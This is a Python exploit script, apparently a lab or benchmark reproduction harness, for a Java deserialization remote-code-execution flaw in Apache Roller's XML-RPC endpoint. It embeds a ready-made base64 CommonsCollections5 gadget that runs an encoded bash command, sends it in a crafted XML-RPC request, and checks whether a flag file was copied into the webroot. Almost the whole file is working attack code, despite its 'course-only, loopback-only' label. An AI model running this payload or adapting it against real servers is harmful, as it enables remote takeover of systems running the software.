#!/usr/bin/env python3
"""
CVE-2023-47640 — Apache Roller XML-RPC Deserialization RCE
Gadget family B: CommonsCollections5
  BadAttributeValueExpException → TiedMapEntry → LazyMap
  → ChainedTransformer → InvokerTransformer → Runtime.exec()

Distinct from family A (CommonsBeanutils1):
  - Entry:  BadAttributeValueExpException  (vs PriorityQueue)
  - Sink:   InvokerTransformer → Runtime.exec()  (vs TemplatesImpl bytecode)

Precomputed gadget — network-only, no docker exec, no runtime ysoserial.
Shell payload: cat /flag*.txt > /usr/local/tomcat/webapps/proof/gadgetB.txt

Authorized, course-only, loopback-only.
"""

import base64
import os
import sys
import time
import urllib.request
import urllib.error

GADGET_B64 = (
    "rO0ABXNyAC5qYXZheC5tYW5hZ2VtZW50LkJhZEF0dHJpYnV0ZVZhbHVlRXhwRXhjZXB0aW9u1Ofa"
    "q2MtRkACAAFMAAN2YWx0ABJMamF2YS9sYW5nL09iamVjdDt4cgATamF2YS5sYW5nLkV4Y2VwdGlv"
    "btD9Hz4aOxzEAgAAeHIAE2phdmEubGFuZy5UaHJvd2FibGXVxjUnOXe4ywMABEwABWNhdXNldAAV"
    "TGphdmEvbGFuZy9UaHJvd2FibGU7TAANZGV0YWlsTWVzc2FnZXQAEkxqYXZhL2xhbmcvU3RyaW5n"
    "O1sACnN0YWNrVHJhY2V0AB5bTGphdmEvbGFuZy9TdGFja1RyYWNlRWxlbWVudDtMABRzdXBwcmVz"
    "c2VkRXhjZXB0aW9uc3QAEExqYXZhL3V0aWwvTGlzdDt4cHEAfgAIcHVyAB5bTGphdmEubGFuZy5T"
    "dGFja1RyYWNlRWxlbWVudDsCRio8PP0iOQIAAHhwAAAAA3NyABtqYXZhLmxhbmcuU3RhY2tUcmFj"
    "ZUVsZW1lbnRhCcWaJjbdhQIACEIABmZvcm1hdEkACmxpbmVOdW1iZXJMAA9jbGFzc0xvYWRlck5h"
    "bWVxAH4ABUwADmRlY2xhcmluZ0NsYXNzcQB+AAVMAAhmaWxlTmFtZXEAfgAFTAAKbWV0aG9kTmFt"
    "ZXEAfgAFTAAKbW9kdWxlTmFtZXEAfgAFTAANbW9kdWxlVmVyc2lvbnEAfgAFeHABAAAAUXQAA2Fw"
    "cHQAJnlzb3NlcmlhbC5wYXlsb2Fkcy5Db21tb25zQ29sbGVjdGlvbnM1dAAYQ29tbW9uc0NvbGxl"
    "Y3Rpb25zNS5qYXZhdAAJZ2V0T2JqZWN0cHBzcQB+AAsBAAAAM3EAfgANcQB+AA5xAH4AD3EAfgAQ"
    "cHBzcQB+AAsBAAAAInEAfgANdAAZeXNvc2VyaWFsLkdlbmVyYXRlUGF5bG9hZHQAFEdlbmVyYXRl"
    "UGF5bG9hZC5qYXZhdAAEbWFpbnBwc3IAH2phdmEudXRpbC5Db2xsZWN0aW9ucyRFbXB0eUxpc3R6"
    "uBe0PKee3gIAAHhweHNyADRvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMua2V5dmFsdWUu"
    "VGllZE1hcEVudHJ5iq3SmznBH9sCAAJMAANrZXlxAH4AAUwAA21hcHQAD0xqYXZhL3V0aWwvTWFw"
    "O3hwdAADZm9vc3IAKm9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5tYXAuTGF6eU1hcG7l"
    "lIKeeRCUAwABTAAHZmFjdG9yeXQALExvcmcvYXBhY2hlL2NvbW1vbnMvY29sbGVjdGlvbnMvVHJh"
    "bnNmb3JtZXI7eHBzcgA6b3JnLmFwYWNoZS5jb21tb25zLmNvbGxlY3Rpb25zLmZ1bmN0b3JzLkNo"
    "YWluZWRUcmFuc2Zvcm1lcjDHl+woepcEAgABWwANaVRyYW5zZm9ybWVyc3QALVtMb3JnL2FwYWNo"
    "ZS9jb21tb25zL2NvbGxlY3Rpb25zL1RyYW5zZm9ybWVyO3hwdXIALVtMb3JnLmFwYWNoZS5jb21t"
    "b25zLmNvbGxlY3Rpb25zLlRyYW5zZm9ybWVyO71WKvHYNBiZAgAAeHAAAAAFc3IAO29yZy5hcGFj"
    "aGUuY29tbW9ucy5jb2xsZWN0aW9ucy5mdW5jdG9ycy5Db25zdGFudFRyYW5zZm9ybWVyWHaQEUEC"
    "sZQCAAFMAAlpQ29uc3RhbnRxAH4AAXhwdnIAEWphdmEubGFuZy5SdW50aW1lAAAAAAAAAAAAAAB4"
    "cHNyADpvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMuZnVuY3RvcnMuSW52b2tlclRyYW5z"
    "Zm9ybWVyh+j/a3t8zjgDAANbAAVpQXJnc3QAE1tMamF2YS9sYW5nL09iamVjdDtMAAtpTWV0aG9k"
    "TmFtZXEAfgAFWwALaVBhcmFtVHlwZXN0ABJbTGphdmEvbGFuZy9DbGFzczt4cHVyABNbTGphdmEu"
    "bGFuZy5PYmplY3Q7kM5YnxBzKWwCAAB4cAAAAAJ0AApnZXRSdW50aW1ldXIAEltMamF2YS5sYW5n"
    "LkNsYXNzO6sW167LzVqZAgAAeHAAAAAAdAAJZ2V0TWV0aG9kdXEAfgAvAAAAAnZyABBqYXZhLmxh"
    "bmcuU3RyaW5noPCkOHo7s0ICAAB4cHZxAH4AL3hzcQB+ACh1cQB+ACwAAAACcHVxAH4ALAAAAAB0"
    "AAZpbnZva2V1cQB+AC8AAAACdnIAEGphdmEubGFuZy5PYmplY3QAAAAAAAAAAAAAAHhwdnEAfgAs"
    "eHNxAH4AKHVyABNbTGphdmEubGFuZy5TdHJpbmc7rdJW5+kde0cCAAB4cAAAAAF0AHBiYXNoIC1j"
    "IHtlY2hvLFkyRjBJQzltYkdGbktpNTBlSFFnUGlBdmRYTnlMMnh2WTJGc0wzUnZiV05oZEM5M1pX"
    "SmhjSEJ6TDNCeWIyOW1MMmRoWkdkbGRFSXVkSGgwfXx7YmFzZTY0LC1kfXxiYXNodAAEZXhlY3Vx"
    "AH4ALwAAAAFxAH4ANHhzcQB+ACRzcgARamF2YS5sYW5nLkludGVnZXIS4qCk94GHOAIAAUkABXZh"
    "bHVleHIAEGphdmEubGFuZy5OdW1iZXKGrJUdC5TgiwIAAHhwAAAAAXNyABFqYXZhLnV0aWwuSGFz"
    "aE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAB3CAAAABAA"
    "AAAAeHg="
)

PROOF_SUFFIX = "/proof/gadgetB.txt"
XMLRPC_SUFFIX = "/roller-services/xmlrpc"


def _build_body(payload_b64: str) -> bytes:
    return (
        '<?xml version="1.0"?>'
        '<methodCall xmlns:ex="http://ws.apache.org/xmlrpc/namespaces/extensions">'
        "<methodName>x</methodName>"
        "<params><param><value>"
        f"<ex:serializable>{payload_b64}</ex:serializable>"
        "</value></param></params>"
        "</methodCall>"
    ).encode()


def _post(url: str, body: bytes) -> str:
    req = urllib.request.Request(
        url, data=body, headers={"Content-Type": "text/xml"}, method="POST",
    )
    with urllib.request.urlopen(req, timeout=15) as resp:
        return resp.read().decode(errors="replace")


def _get(url: str, retries: int = 4, delay: float = 2.0) -> str | None:
    for i in range(retries):
        try:
            with urllib.request.urlopen(url, timeout=10) as resp:
                if resp.status == 200:
                    return resp.read().decode().strip()
        except urllib.error.HTTPError:
            pass
        if i < retries - 1:
            time.sleep(delay)
    return None


def main() -> None:
    target = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080"
    expected_flag = os.environ.get("ARES_RUN_FLAG", "")

    xmlrpc_url = target.rstrip("/") + XMLRPC_SUFFIX
    proof_url = target.rstrip("/") + PROOF_SUFFIX

    print("[*] gadget: CommonsCollections5")
    print("[*] chain:  BadAttributeValueExpException -> TiedMapEntry -> LazyMap")
    print("[*]         -> ChainedTransformer -> InvokerTransformer -> Runtime.exec()")
    print(f"[*] target: {xmlrpc_url}")

    body = _build_body(GADGET_B64)
    print(f"[*] sending {len(body)} byte XML-RPC request")
    _post(xmlrpc_url, body)

    print(f"[*] checking proof at {proof_url}")
    content = _get(proof_url)

    if content is None:
        print("[-] proof file not served")
        print("not_reproduced")
        sys.exit(1)

    if expected_flag and expected_flag.strip() in content:
        print("[+] flag value matches ARES_RUN_FLAG")
    elif expected_flag:
        print("[-] proof file served but flag mismatch")
        print("not_reproduced")
        sys.exit(1)
    else:
        print("[+] proof file served (no ARES_RUN_FLAG to compare)")

    print("reproduced")


if __name__ == "__main__":
    main()
